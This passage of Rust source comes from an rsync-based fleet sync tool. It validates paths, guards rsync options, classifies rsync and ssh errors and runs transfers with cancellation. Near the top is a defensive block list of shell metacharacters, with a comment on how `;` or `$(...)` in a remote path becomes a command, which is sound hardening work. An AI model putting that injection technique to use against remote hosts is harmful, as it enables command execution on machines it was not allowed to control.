/// expands, as used by the documented `@queues:~/ws` profile destination.
/// The same mechanism means a path containing `;`, `$(…)` or a
/// backtick is a command, on a machine the operator reached with an SSH key.
/// This module already defends against *option* injection with `--`, and
/// `render` exists so that nothing spacedeck sends is ever assembled by a shell;
/// the remote rsync path was the one place where a shell still assembled
/// something.
///
/// The alternative, `rsync -s`, is what the manual recommends and it cannot be
/// used here: `--protect-args` stops the remote shell expanding anything, `~`
/// included, so it would break every `to = "@queues:~/ws"` in the documentation
/// and in the operator's own configuration. Refusing the characters keeps `~`
/// and keeps globs, which are the two expansions profiles actually use.
fn unsafe_remote_character(path: &str) -> Option<char> {
    path.chars().find(|c| {
        matches!(
            c,
            ';' | '&'
                | '|'
                | '$'
                | '`'
                | '('
                | ')'
                | '<'
                | '>'
                | '{'
                | '}'
                | '\n'
                | '\r'
                | '"'
                | '\''
                | '\\'
        )
    })
}

/// Whether a profile-supplied option can replace the generated remote rsync
/// path. Rsync accepts the documented long spelling with either a separate
/// value or `=value`; older parsers also accepted unambiguous long prefixes,
/// so those prefixes are refused too when the guard is enabled.
fn has_rsync_path_override(args: &[String]) -> bool {
    args.iter().any(|argument| {
        let Some(option) = argument.strip_prefix("--") else {
            return false;
        };
        let name = option.split_once('=').map_or(option, |(name, _)| name);
        "rsync-path".starts_with(name) && name.starts_with("rsync")
    })
}

/// Whether profile arguments attempt to terminate rsync's option list.
///
/// Spacedeck appends its own separator after generated options, including the
/// guarded `--rsync-path` value. A user separator would make those generated
/// values positional operands, so it is refused without echoing any opaque
/// option or value.
fn has_rsync_option_terminator(args: &[String]) -> bool {
    args.iter().any(|argument| argument == "--")
}

/// Whether profile arguments enable any rsync deletion mode.
///
/// Long options have accepted unambiguous prefixes for years, so a local
/// transfer must treat `--del`, `--delete-b`, and the other prefixes as
/// destructive too. Stop at `--`: arguments after it are paths, not options.
fn has_rsync_delete_option(args: &[String]) -> bool {
    for argument in args {
        if argument == "--" {
            break;
        }
        let Some(option) = argument.strip_prefix("--") else {
            continue;
        };
        let name = option.split_once('=').map_or(option, |(name, _)| name);
        if name.starts_with("delete") || (name.starts_with("del") && "delete".starts_with(name)) {
            return true;
        }
    }
    false
}

fn is_named_user_tilde(path: &str) -> bool {
    path.starts_with('~') && path != "~" && !path.starts_with("~/")
}

/// Whether the effective rsync invocation is read-only.
///
/// Rsync accepts the long spelling, `-n`, and `-n` combined with other short
/// flags such as `-an`. Stop at the profile's `--` separator so a source path
/// containing `-n` cannot change transfer side effects.
pub(crate) fn is_dry_run(argv: &[String]) -> bool {
    for argument in argv.iter().skip(1) {
        if argument == "--" {
            break;
        }
        if let Some(option) = argument.strip_prefix("--") {
            let name = option.split_once('=').map_or(option, |(name, _)| name);
            // Rsync accepts the unambiguous long prefixes --dry, --dry-r, and
            // --dry-run. The minimum three characters avoid treating --d as
            // dry-run when another long option could also match it.
            if name.len() >= 3 && "dry-run".starts_with(name) {
                return true;
            }
        }
        if argument == "-n"
            || (argument.starts_with('-')
                && !argument.starts_with("--")
                && argument[1..].contains('n'))
        {
            return true;
        }
    }
    false
}

fn local_path(name: &str, raw: &str) -> Result<String, SyncError> {
    if raw.is_empty() || raw.contains('\0') {
        return Err(SyncError::LocalPathInvalid {
            name: name.to_owned(),
            path: raw.to_owned(),
            reason: "path must be non-empty and contain no NUL".to_owned(),
        });
    }
    if is_named_user_tilde(raw) {
        return Err(SyncError::LocalPathInvalid {
            name: name.to_owned(),
            path: raw.to_owned(),
            reason: "named-user ~ expansion is not supported; use ~ or ~/...".to_owned(),
        });
    }
    let expanded = expand_home(raw);
    if expanded.starts_with('~') {
        return Err(SyncError::LocalPathInvalid {
            name: name.to_owned(),
            path: raw.to_owned(),
            reason: "HOME is unavailable for ~ expansion".to_owned(),
        });
    }
    let path = std::path::Path::new(&expanded);
    if !path.is_absolute() {
        if expanded.contains(':') {
            return Err(SyncError::LocalPathInvalid {
                name: name.to_owned(),
                path: raw.to_owned(),
                reason: "relative paths containing ':' would be interpreted as remote by rsync"
                    .to_owned(),
            });
        }
        return resolve_local_relative_path(name, raw, path);
    }
    Ok(expanded)
}

#[cfg(feature = "system")]
fn resolve_local_relative_path(
    name: &str,
    raw: &str,
    path: &std::path::Path,
) -> Result<String, SyncError> {
    let current = std::env::current_dir().map_err(|error| SyncError::LocalPathResolution {
        name: name.to_owned(),
        path: raw.to_owned(),
        reason: error.to_string(),
    })?;
    current
        .join(path)
        .to_str()
        .map(str::to_owned)
        .ok_or_else(|| SyncError::LocalPathResolution {
            name: name.to_owned(),
            path: raw.to_owned(),
            reason: "current directory or path is not valid UTF-8".to_owned(),
        })
}

#[cfg(not(feature = "system"))]
fn resolve_local_relative_path(
    name: &str,
    raw: &str,
    _path: &std::path::Path,
) -> Result<String, SyncError> {
    Err(SyncError::LocalPathResolution {
        name: name.to_owned(),
        path: raw.to_owned(),
        reason: "resolving a relative local path requires system support".to_owned(),
    })
}

fn validate_local_transfer(
    name: &str,
    sources: &[String],
    destination: &str,
    delete: bool,
) -> Result<(), SyncError> {
    // Re-run syntax validation on the effective paths at execution time. The
    // paths are already expanded, so this does not perform a second HOME
    // substitution.
    for path in sources {
        local_path(name, path)?;
    }
    local_path(name, destination)?;
    if !delete {
        return Ok(());
    }
    let destination_identity = canonicalize_local_path(name, destination)?;
    for source in sources {
        let source_identity = canonicalize_local_path(name, source)?;
        if source_identity == destination_identity
            || source_identity.starts_with(&destination_identity)
            || destination_identity.starts_with(&source_identity)
        {
            return Err(SyncError::LocalPathOverlap {
                name: name.to_owned(),
                source_path: source.clone(),
                destination: destination.to_owned(),
            });
        }
    }
    Ok(())
}

#[cfg(feature = "system")]
fn canonicalize_local_path(name: &str, path: &str) -> Result<std::path::PathBuf, SyncError> {
    let mut probe = std::path::PathBuf::from(path);
    let mut missing = Vec::new();
    loop {
        match std::fs::symlink_metadata(&probe) {
            Ok(_) => break,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                let Some(component) = probe.components().next_back() else {
                    break;
                };
                if matches!(
                    component,
                    std::path::Component::Prefix(_) | std::path::Component::RootDir
                ) {
                    break;
                }
                missing.push(component.as_os_str().to_owned());
                if !probe.pop() {
                    break;
                }
            }
            Err(error) => {
                return Err(SyncError::LocalPathResolution {
                    name: name.to_owned(),
                    path: path.to_owned(),
                    reason: error.to_string(),
                });
            }
        }
    }
    let mut canonical = probe
        .canonicalize()
        .map_err(|error| SyncError::LocalPathResolution {
            name: name.to_owned(),
            path: path.to_owned(),
            reason: error.to_string(),
        })?;
    for component in missing.iter().rev() {
        canonical.push(component);
    }
    Ok(normalize_lexical_path(&canonical))
}

#[cfg(not(feature = "system"))]
fn canonicalize_local_path(name: &str, path: &str) -> Result<std::path::PathBuf, SyncError> {
    Err(SyncError::LocalPathResolution {
        name: name.to_owned(),
        path: path.to_owned(),
        reason: "local filesystem resolution requires system support".to_owned(),
    })
}

#[cfg(feature = "system")]
fn normalize_lexical_path(path: &std::path::Path) -> std::path::PathBuf {
    let mut normalized = std::path::PathBuf::new();
    for component in path.components() {
        match component {
            std::path::Component::Prefix(prefix) => normalized.push(prefix.as_os_str()),
            std::path::Component::RootDir => normalized.push(component.as_os_str()),
            std::path::Component::CurDir => {}
            std::path::Component::ParentDir => {
                let _ = normalized.pop();
            }
            std::path::Component::Normal(part) => normalized.push(part),
        }
    }
    normalized
}

#[cfg(feature = "system")]
fn local_destination_parent(path: &str) -> std::path::PathBuf {
    let trimmed = path.trim_end_matches(std::path::MAIN_SEPARATOR);
    let trimmed = if trimmed.is_empty() { "/" } else { trimmed };
    std::path::Path::new(trimmed)
        .parent()
        .unwrap_or_else(|| std::path::Path::new("/"))
        .to_path_buf()
}

fn expand_home(path: &str) -> String {
    let Some(home) = std::env::var_os("HOME") else {
        return path.to_owned();
    };
    let home = home.to_string_lossy();
    if path == "~" {
        return home.into_owned();
    }
    match path.strip_prefix("~/") {
        Some(rest) => format!("{home}/{rest}"),
        None => path.to_owned(),
    }
}

/// The first `{name}` in `text` that is not `{host}`.
fn unknown_variable(text: &str) -> Option<String> {
    let mut rest = text;
    while let Some(open) = rest.find('{') {
        let after = &rest[open + 1..];
        let close = after.find('}')?;
        let name = &after[..close];
        if name != "host" {
            return Some(name.to_owned());
        }
        rest = &after[close + 1..];
    }
    None
}

/// Looks a profile up by name.
///
/// # Errors
///
/// [`SyncError::NoSuchProfile`], with the known names, because a typo in a
/// profile name is the commonest way to run the wrong transfer.
pub fn lookup<'a>(
    profiles: &'a BTreeMap<String, SyncProfile>,
    name: &str,
) -> Result<&'a SyncProfile, SyncError> {
    profiles.get(name).ok_or_else(|| SyncError::NoSuchProfile {
        name: name.to_owned(),
        hint: crate::hostset::did_you_mean(name, profiles.keys().map(String::as_str))
            .map(|known| format!(" (did you mean {known}?)"))
            .unwrap_or_default(),
        known: profiles
            .keys()
            .map(String::as_str)
            .collect::<Vec<_>>()
            .join(", "),
    })
}

/// Why `sync` alone could not reach a host, when spacedeck's own host table
/// can.
///
/// Returns a sentence only when there is a real disagreement to report: the
/// alias OpenSSH refused to resolve is one `ssh_config` gives a `HostName` for.
/// Silence otherwise — a name that neither side knows is a typo, and rsync has
/// already said so.
///
/// Gated with the rest of the `rsync` machinery: `ssh_config` resolution and
/// running a transfer are the same feature, and the browser build has neither.
#[cfg(feature = "system")]
#[must_use]
pub fn alias_resolution_hint(
    alias: &str,
    ssh_config: &crate::ssh::SshConfigFile,
    config_path: &std::path::Path,
) -> Option<String> {
    let resolved = ssh_config.resolve(alias, "");
    if resolved.hostname == alias {
        return None;
    }
    Some(format!(
        "sync hands the alias to rsync, which resolves it with the system ssh;          every other verb resolves it here, from {}, where {alias} is {}.          The two are not reading the same file",
        config_path.display(),
        resolved.hostname,
    ))
}

#[cfg(feature = "system")]
/// Cooperative cancellation shared by a sync watch and its active transfers.
///
/// The token is deliberately small and local to the sync layer. It does not
/// detach a process: a transfer observes it, kills its owned child, waits for
/// that child, and drains the bounded output readers before returning.
#[derive(Clone, Debug, Default)]
pub struct SyncCancellation {
    inner: std::sync::Arc<SyncCancellationState>,
}

#[cfg(feature = "system")]
#[derive(Debug)]
struct SyncCancellationState {
    cancelled: std::sync::atomic::AtomicBool,
    notify: tokio::sync::Notify,
}

#[cfg(feature = "system")]
impl Default for SyncCancellationState {
    fn default() -> Self {
        Self {
            cancelled: std::sync::atomic::AtomicBool::new(false),
            notify: tokio::sync::Notify::new(),
        }
    }
}

#[cfg(feature = "system")]
impl SyncCancellation {
    /// Creates a token in the active state.
    #[must_use]
    pub fn new() -> Self {
        Self::default()
    }

    /// Requests cancellation. Repeated requests are harmless.
    pub fn cancel(&self) {
        if !self
            .inner
            .cancelled
            .swap(true, std::sync::atomic::Ordering::Release)
        {
            self.inner.notify.notify_waiters();
        }
    }

    /// Whether cancellation has been requested.
    #[must_use]
    pub fn is_cancelled(&self) -> bool {
        self.inner
            .cancelled
            .load(std::sync::atomic::Ordering::Acquire)
    }

    async fn cancelled(&self) {
        if self.is_cancelled() {
            return;
        }
        let notified = self.inner.notify.notified();
        tokio::pin!(notified);
        // Register before checking the flag again. Without this, a cancel
        // between constructing and first polling `notified` could be consumed
        // by `notify_waiters` while this future was still unregistered.
        let _ = notified.as_mut().enable();
        if self.is_cancelled() {
            return;
        }
        notified.await;
    }
}

/// Whether every rsync diagnostic in `stderr` says only that a source is
/// absent.
///
/// rsync reports an absent source root as `link_stat "<path>" failed` (a
/// missing file or directory) or `change_dir "<path>" failed` (a missing
/// directory with a trailing slash), and closes with its generic exit-23
/// summary. Exit 23 is shared with every other partial failure, and one run
/// can have both causes — a missing sibling *and* a file that could not be
/// read — so finding the missing-source line is not enough: every line rsync
/// itself wrote (`rsync:`, `rsync error:`, `rsync warning:`) has to be one of
/// those two shapes, and at least one has to be the missing source. Anything
/// unrecognised, a localized rsync included, keeps the transfer a failure.
///
/// Lines rsync did not write — ssh's known-hosts notices, a login banner — are
/// the transport's, and say nothing about what the transfer found.
#[cfg(any(test, feature = "system"))]
fn only_missing_source_diagnostics(stderr: &str) -> bool {
    let mut missing = false;
    for line in stderr.lines().map(str::trim) {
        match rsync_diagnostic(line) {
            // Not rsync's line, or the summary that accompanies any 23.
            None | Some(RsyncDiagnostic::PartialTransferSummary) => {}
            Some(RsyncDiagnostic::MissingSource) => missing = true,
            Some(RsyncDiagnostic::Other) => return false,
        }
    }
    missing
}

/// What one line of rsync's stderr says, for [`only_missing_source_diagnostics`].
#[cfg(any(test, feature = "system"))]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RsyncDiagnostic {
    /// `rsync: [sender] link_stat|change_dir "<path>" failed: No such file or
    /// directory (2)`.
    MissingSource,
    /// `rsync error: some files/attrs were not transferred ... (code 23) ...`.
    PartialTransferSummary,
    /// Any other rsync diagnostic.
    Other,
}

/// Classifies one trimmed stderr line; `None` when rsync did not write it.
#[cfg(any(test, feature = "system"))]
fn rsync_diagnostic(line: &str) -> Option<RsyncDiagnostic> {
    if let Some(message) = line.strip_prefix("rsync:") {
        // rsync 3.2 tags the role (`[sender]`, `[receiver]`, `[generator]`);
        // earlier releases do not.
        let message = message.trim_start();
        let message = match message.strip_prefix('[') {
            Some(tagged) => tagged.split_once("] ").map_or(message, |(_, rest)| rest),
            None => message,
        };
        // `change_dir#3` is the receiver failing to enter the *destination*,
        // which is why the quote after the name is part of the match.
        let missing = (message.starts_with("link_stat \"") || message.starts_with("change_dir \""))
            && message.ends_with("\" failed: No such file or directory (2)");
        return Some(if missing {
            RsyncDiagnostic::MissingSource
        } else {
            RsyncDiagnostic::Other
        });
    }
    if let Some(message) = line.strip_prefix("rsync error:") {
        let summary = message
            .trim_start()
            .starts_with("some files/attrs were not transferred")
            && message.contains("(code 23)");
        return Some(if summary {
            RsyncDiagnostic::PartialTransferSummary
        } else {
            RsyncDiagnostic::Other
        });
    }
    line.starts_with("rsync warning:")
        .then_some(RsyncDiagnostic::Other)
}

#[cfg(feature = "system")]
mod run {
    use std::path::Path;
    use std::process::{ExitStatus, Stdio};
    use std::time::Duration;

    use futures::stream::StreamExt as _;

    use super::{
        SyncCancellation, SyncError, Transfer, is_dry_run, only_missing_source_diagnostics,
        validate_local_transfer,
    };

    /// Maximum output retained for either stream of one local process.
    pub const OUTPUT_CEILING_BYTES: usize = crate::transport::OUTPUT_CEILING_BYTES;

    const OUTPUT_STREAMS_PER_TRANSFER: usize = 2;
    const OUTPUT_STREAMS_PER_TRANSFER_WITH_VERIFY: usize = 4;

    /// How often a running child is checked between cancellation notifications.
    const CHILD_POLL_INTERVAL: Duration = Duration::from_millis(10);

    /// How long a reader is allowed to drain after the owned child has exited.
    ///
    /// A direct child can inherit the output descriptors through an ssh or
    /// rsync descendant. Such a descriptor may stay open after the direct
    /// child is reaped; bounded waiting keeps cancellation from becoming a
    /// second unbounded lifetime while still giving ordinary readers time to
    /// reach EOF.
    const OUTPUT_DRAIN_TIMEOUT: Duration = Duration::from_secs(1);

    /// How long cancellation waits for the owned child to be reaped.
    ///
    /// A failed kill must not turn cancellation into an unbounded wait. A
    /// caller can still observe the typed process error and decide whether a
    /// remote reconciliation is needed.
    const CHILD_REAP_TIMEOUT: Duration = Duration::from_secs(1);

    /// What one transfer did.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub struct TransferOutcome {
        /// Inventory name of the host.
        pub host: String,
        /// `rsync`'s exit code.
        pub exit: i32,
        /// Its stdout, which carries the `--stats` block.
        pub stdout: String,
        /// Its stderr.
        pub stderr: String,
        /// The verify hook's exit code, when the profile has one.
        pub verify_exit: Option<i32>,
        /// Whether either process output or the aggregate result was shortened.
        pub truncated: bool,
    }

    /// Whether every transfer of a fan-out failed only for a missing source.
    #[must_use]
    pub fn every_source_absent(outcomes: &[TransferOutcome]) -> bool {
        !outcomes.is_empty() && outcomes.iter().all(TransferOutcome::source_absent)
    }

    impl TransferOutcome {
        /// Whether the transfer and its verification both succeeded.
        #[must_use]
        pub fn ok(&self) -> bool {
            self.exit == 0 && self.verify_exit.is_none_or(|code| code == 0)
        }

        /// Whether retained output does not contain the complete process
        /// output.
        #[must_use]
        pub fn output_truncated(&self) -> bool {
            self.truncated
        }

        /// Whether the transfer failed only because its source is not there.
        ///
        /// This is the ordinary state of a fleet-wide pull, not a fault: a
        /// profile names `~/ws/project/logs` on six machines and two of them
        /// have not run the workload yet. rsync exits 23 and says so on
        /// stderr, which is indistinguishable at a glance from a real partial
        /// failure — so a person who pulls every day learns that `sync` always
        /// prints an error and stops reading them, which is the failure mode
        /// worth avoiding.
        ///
        /// Deliberately narrow: exit 23 alone is not enough, because 23 also
        /// covers a transfer that genuinely lost files, and neither is the
        /// missing-source message, because one run can report it beside a
        /// real failure. Every rsync diagnostic has to be the missing source
        /// or the exit-23 summary (`only_missing_source_diagnostics`), and
        /// anything else stays a failure. That judgement needs every line, so
        /// output cut at the retention cap is never classified absent: the
        /// line it lost may be the real failure.
        #[must_use]
        pub fn source_absent(&self) -> bool {
            self.exit == 23 && !self.truncated && only_missing_source_diagnostics(&self.stderr)
        }

        /// Whether this transfer counts against the fan-out it belongs to.
        ///
        /// A missing source is an idle host unless every host reports it
        /// ([`every_source_absent`]), which is what a mistyped path in the
        /// profile looks like. Every face scores `sync`, `copy` and `fetch`
        /// this way; the host's own row still says nothing was transferred.
        #[must_use]
        pub fn fails_fan_out(&self, every_source_absent: bool) -> bool {
            !self.ok() && (every_source_absent || !self.source_absent())
        }

        /// Whether the transfer failed because the host could not be reached.
        ///
        /// rsync tunnels over ssh and reports the failure as its own: exit 255
        /// and three lines of stack, the first of which is ssh's. Printed raw,
        /// a fleet-wide sync with sixteen machines down says forty-eight lines
        /// about a fact `run` states in one — and the lines that matter, from
        /// the hosts that did answer, scroll away above them.
        ///
        /// Narrow on purpose, like [`source_absent`](Self::source_absent):
        /// exit 255 is rsync's "protocol/other error" and covers more than an
        /// unreachable host, so ssh's own diagnostic has to be present too.
        #[must_use]
        pub fn unreachable(&self) -> bool {
            self.exit == 255
                && self.stderr.lines().any(|line| {
                    let line = line.trim_start();
                    line.starts_with("ssh:")
                        && (line.contains("No route to host")
                            || line.contains("Connection timed out")
                            || line.contains("Connection refused")
                            || line.contains("Name or service not known")
                            || line.contains("Could not resolve hostname"))
                })
        }

        /// The alias OpenSSH could not turn into an address, when that is why
        /// this transfer failed.
        ///
        /// Worth separating from the other unreachable causes because it is the
        /// one that means *the two host tables disagree* rather than *the
        /// machine is off*. `sync` is the only verb that goes through the
        /// system `ssh` (the stated exception), and OpenSSH roots
        /// `~/.ssh/config` at the passwd home while spacedeck roots it at
        /// `$HOME`. Where those differ, a host every other verb reaches is one
        /// `sync` cannot, and ssh's own message names neither cause.
        #[must_use]
        pub fn alias_unresolved(&self) -> Option<&str> {
            const MARK: &str = "Could not resolve hostname ";
            self.stderr
                .lines()
                .map(str::trim_start)
                .filter(|line| line.starts_with("ssh:"))
                .find_map(|line| line.split_once(MARK))
                .map(|(_, rest)| rest.split(':').next().unwrap_or(rest).trim())
                .filter(|alias| !alias.is_empty())
        }

        /// The one-line reason a host was unreachable, without rsync's stack.
        ///
        /// Falls back to the whole of stderr rather than inventing a summary:
        /// an unrecognised failure is better shown in full than paraphrased.
        #[must_use]
        pub fn unreachable_reason(&self) -> String {
            self.stderr
                .lines()
                .map(str::trim_start)
                .find(|line| line.starts_with("ssh:"))
                .map_or_else(
                    || self.stderr.trim().to_owned(),
                    |line| line.trim_start_matches("ssh:").trim().to_owned(),
                )
        }

        /// The `Number of ... files transferred` line, when `--stats` produced
        /// one.
        ///
        /// Parsed rather than the whole block because the block is twenty lines
        /// and a fleet-wide sync would bury the outcome in them.
        #[must_use]
        pub fn files_transferred(&self) -> Option<u64> {
            self.stdout
                .lines()
                .find(|l| l.starts_with("Number of regular files transferred:"))
                .and_then(|l| l.rsplit(':').next())
                .and_then(|n| n.trim().replace(',', "").parse().ok())
        }
    }

    /// Whether these transfers can safely run at the same time.
    ///
    /// They can when no two of them write to the same place. A push is naturally
    /// distinct — each host is its own destination — but a *pull* is only
    /// distinct if the profile's `into` carries `{host}`, and nothing requires
    /// it to. Without it, ten machines pull into one directory: run serially
    /// that is "the last one home wins", which is merely wrong, and run
    /// concurrently it is several rsyncs interleaving into the same tree, which
    /// is worse. So the profile decides the concurrency rather than a flag.
    #[must_use]
    pub fn can_run_concurrently(transfers: &[Transfer]) -> bool {
        let mut seen = std::collections::BTreeSet::new();
        transfers.iter().all(|t| {
            // A remote destination is a path *on that host*, and a push names
            // the same path on every one of them — `to = "@queues:~/ws"` is one
            // string and ten directories. Keying on the path alone called every
            // push a collision and serialised exactly the case this is for.
            let owner = t.destination_is_remote.then_some(t.host.as_str());
            seen.insert((owner, t.destination.as_str()))
        })
    }

    struct ProcessOutput {
        status: ExitStatus,
        stdout: Vec<u8>,
        stderr: Vec<u8>,
        truncated: bool,
    }

    /// A pull destination and the directories this operation created while
    /// preparing it.
    ///
    /// `create_dir_all` does not say which path components it created. That
    /// makes a later cleanup either leave parents behind or guess at
    /// ownership. Creating one component at a time gives this operation an
    /// exact rollback set. A successful `create_dir` is the ownership proof;
    /// an `AlreadyExists` result is never added to that set.
    struct DestinationGuard {
        created: Vec<CreatedDirectory>,
    }

    struct CreatedDirectory {
        path: std::path::PathBuf,
        #[cfg(unix)]
        identity: DirectoryIdentity,
    }

    #[cfg(unix)]
    #[derive(Clone, Copy, PartialEq, Eq)]
    struct DirectoryIdentity {
        device: u64,
        inode: u64,
    }

    #[cfg(unix)]
    fn directory_identity(path: &Path) -> Result<DirectoryIdentity, std::io::Error> {
        use std::os::unix::fs::MetadataExt as _;

        let metadata = std::fs::symlink_metadata(path)?;
        Ok(DirectoryIdentity {
            device: metadata.dev(),
            inode: metadata.ino(),
        })
    }

    impl DestinationGuard {
        fn prepare(path: &Path) -> Result<Self, std::io::Error> {
            let mut current = std::path::PathBuf::new();
            let mut guard = Self {
                created: Vec::new(),
            };
            for component in path.components() {
                current.push(component.as_os_str());
                match std::fs::create_dir(&current) {
                    Ok(()) => {
                        #[cfg(unix)]
                        let identity = directory_identity(&current)?;
                        guard.created.push(CreatedDirectory {
                            path: current.clone(),
                            #[cfg(unix)]
                            identity,
                        });
                    }
                    Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => {
                        // `create_dir` is the ownership decision. This check
                        // only validates that a pre-existing component is a
                        // directory; it never turns it into an owned path.
                        if !std::fs::metadata(&current)?.is_dir() {
                            return Err(std::io::Error::new(
                                std::io::ErrorKind::NotADirectory,
                                format!("{} is not a directory", current.display()),
                            ));
                        }
                    }
                    Err(error) => return Err(error),
                }
            }
            Ok(guard)
        }

        fn commit(&mut self) {
            self.created.clear();
        }

        fn cleanup(&mut self) {
            for created in self.created.iter().rev() {
                #[cfg(unix)]
                if directory_identity(&created.path).ok() != Some(created.identity) {
                    continue;
                }
                // Empty-only removal preserves partial transfers and a path
                // that another operation populated after this one created it.
                let _ = std::fs::remove_dir(&created.path);
            }
            self.created.clear();
        }
    }

    impl Drop for DestinationGuard {
        fn drop(&mut self) {
            self.cleanup();
        }
    }

    /// Starts one local process with pipes owned by this operation.
    fn spawn_process(
        argv: &[String],
        cwd: Option<&Path>,
        command: &'static str,
    ) -> Result<tokio::process::Child, SyncError> {
        let Some(program) = argv.first() else {
            return Err(SyncError::EmptyCommand { command });
        };
        let mut command_line = tokio::process::Command::new(program);
        command_line
            .args(&argv[1..])
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            // This is only the fallback for an externally aborted future. The
            // cooperative cancellation path below still kills and waits
            // explicitly, because Tokio can only best-effort reap in Drop.
            .kill_on_drop(true);
        if let Some(cwd) = cwd {
            command_line.current_dir(cwd);
        }
        command_line
            .spawn()
            .map_err(|error| SyncError::NotRunnable {
                message: format!("{command}: {error}"),
            })
    }

    /// Joins bounded stream readers, aborting them if an inherited descriptor
    /// stays open after the direct child is gone.
    async fn drain_readers(
        stdout: &mut tokio::task::JoinHandle<Result<(Vec<u8>, bool), std::io::Error>>,
        stderr: &mut tokio::task::JoinHandle<Result<(Vec<u8>, bool), std::io::Error>>,
        command: &'static str,
    ) -> Result<(Vec<u8>, Vec<u8>, bool), SyncError> {
        let joined = tokio::time::timeout(OUTPUT_DRAIN_TIMEOUT, async {
            tokio::join!((&mut *stdout), (&mut *stderr))
        })
        .await;
        let Ok(joined) = joined else {
            stdout.abort();
            stderr.abort();
            let _ = stdout.await;
            let _ = stderr.await;
            return Ok((Vec::new(), Vec::new(), true));
        };
        let (stdout, stderr) = joined;
        let stdout = stdout.map_err(|error| SyncError::NotRunnable {
            message: format!("{command} stdout reader failed: {error}"),
        })?;
        let stderr = stderr.map_err(|error| SyncError::NotRunnable {
            message: format!("{command} stderr reader failed: {error}"),
        })?;
        let stdout = stdout.map_err(|error| SyncError::NotRunnable {
            message: format!("could not read {command} stdout: {error}"),
        })?;
        let stderr = stderr.map_err(|error| SyncError::NotRunnable {
            message: format!("could not read {command} stderr: {error}"),
        })?;
        Ok((stdout.0, stderr.0, stdout.1 || stderr.1))
    }

    /// Runs a process while retaining bounded output and owning cancellation.
    async fn run_process(
        argv: &[String],
        cwd: Option<&Path>,
        cancellation: &SyncCancellation,
        remote_state_unknown: bool,
        command: &'static str,
        output_ceiling: usize,
    ) -> Result<ProcessOutput, SyncError> {
        if cancellation.is_cancelled() {
            return Err(SyncError::Cancelled {
                remote_state_unknown: false,
            });
        }
        let mut child = spawn_process(argv, cwd, command)?;
        let stdout = child.stdout.take().ok_or_else(|| SyncError::NotRunnable {
            message: format!("{command} stdout pipe was not available"),
        })?;
        let stderr = child.stderr.take().ok_or_else(|| SyncError::NotRunnable {
            message: format!("{command} stderr pipe was not available"),
        })?;
        // Both streams are consumed independently. Reading one to EOF first
        // can deadlock a child that fills the other pipe, while `output()` also
        // retained both streams without a bound.
        let mut stdout_reader =
            tokio::spawn(crate::transport::read_bounded(stdout, output_ceiling));
        let mut stderr_reader =
            tokio::spawn(crate::transport::read_bounded(stderr, output_ceiling));

        let status = loop {
            if cancellation.is_cancelled() {
                // `start_kill` is synchronous; the bounded wait below keeps
                // this path finite even when a kill races with natural exit
                // or the operating system refuses the signal.
                let kill_error = child.start_kill().err();
                let wait = tokio::time::timeout(CHILD_REAP_TIMEOUT, child.wait()).await;
                let drained = drain_readers(&mut stdout_reader, &mut stderr_reader, command).await;
                let wait_error = match wait {
                    Ok(Ok(_)) => None,
                    Ok(Err(error)) => Some(format!("could not reap cancelled {command}: {error}")),
                    Err(_) => Some(format!(
                        "could not reap cancelled {command} within {} second(s)",
                        CHILD_REAP_TIMEOUT.as_secs()
                    )),
                };
                if let Some(message) = wait_error {
                    let message = match kill_error {
                        Some(error) => format!("{message}; could not request kill: {error}"),
                        None => message,
                    };
                    return Err(SyncError::NotRunnable { message });
                }
                drained?;
                return Err(SyncError::Cancelled {
                    remote_state_unknown,
                });
            }
            match child.try_wait() {
                Ok(Some(status)) => break status,
                Ok(None) => {
                    tokio::select! {
                        () = cancellation.cancelled() => {}
                        () = tokio::time::sleep(CHILD_POLL_INTERVAL) => {}
                    }
                }
                Err(error) => {
                    let _ = child.start_kill();
                    let _ = tokio::time::timeout(CHILD_REAP_TIMEOUT, child.wait()).await;
                    let _ = drain_readers(&mut stdout_reader, &mut stderr_reader, command).await;
                    return Err(SyncError::NotRunnable {
                        message: format!("could not poll {command}: {error}"),
                    });
                }
            }
        };

        let (stdout, stderr, truncated) =
            drain_readers(&mut stdout_reader, &mut stderr_reader, command).await?;
        // Once `try_wait` observed a terminal status, completion owns this
        // transfer. Cancellation can race the reader drain, but it cannot turn
        // a process that already exited into a cancellation after the fact.
        // Cancellation observed before that status takes the branch above.
        Ok(ProcessOutput {
            status,
            stdout,
            stderr,
            truncated,
        })
    }

    fn truncate_to(text: &mut String, max_bytes: usize) -> bool {
        let length = crate::contract::utf8_prefix_len(text, max_bytes);
        let truncated = length < text.len();
        text.truncate(length);
        truncated
    }

    /// Applies the remaining aggregate response budget to one outcome.
    fn cap_one_output(outcome: &mut TransferOutcome, remaining: &mut usize) {
        outcome.truncated |= truncate_to(&mut outcome.stdout, *remaining);
        *remaining = remaining.saturating_sub(outcome.stdout.len());
        outcome.truncated |= truncate_to(&mut outcome.stderr, *remaining);
        *remaining = remaining.saturating_sub(outcome.stderr.len());
    }

    fn decode_output(bytes: Vec<u8>) -> String {
        match String::from_utf8(bytes) {
            Ok(text) => text,
            Err(error) => String::from_utf8_lossy(error.as_bytes()).into_owned(),
        }
    }

    /// Per-stream ceiling used by a bounded fan-out.
    ///
    /// At most four process streams can be live for one transfer: rsync's
    /// stdout/stderr and, while verification runs, the verifier's
    /// stdout/stderr. `decode_output` moves valid bytes into the outcome
    /// without a second allocation, so giving each transfer an equal share
    /// bounds completed outcomes plus active readers by the aggregate ceiling,
    /// regardless of completion order or configured concurrency.
    fn aggregate_stream_ceiling(transfer_count: usize, verify: bool) -> usize {
        let count = transfer_count.max(1);
        let streams = if verify {
            OUTPUT_STREAMS_PER_TRANSFER_WITH_VERIFY
        } else {
            OUTPUT_STREAMS_PER_TRANSFER
        };
        (crate::contract::AGGREGATE_OUTPUT_CEILING_BYTES / count / streams)
            .min(OUTPUT_CEILING_BYTES)
    }

    /// Runs every transfer, concurrently when that is safe.
    ///
    /// Serially, a fleet-wide sync paid each unreachable host's ssh timeout
    /// before starting the next: `sync push-dotfiles --plan` across five hosts,
    /// three of them off, took 33.7s to move nothing. Outcomes keep the order
    /// of `transfers` either way, so no caller's output changes.
    ///
    /// # Errors
    ///
    /// The first [`SyncError`] any transfer returns.
    pub async fn execute_all(
        transfers: &[Transfer],
        verify: &[String],
        concurrency: usize,
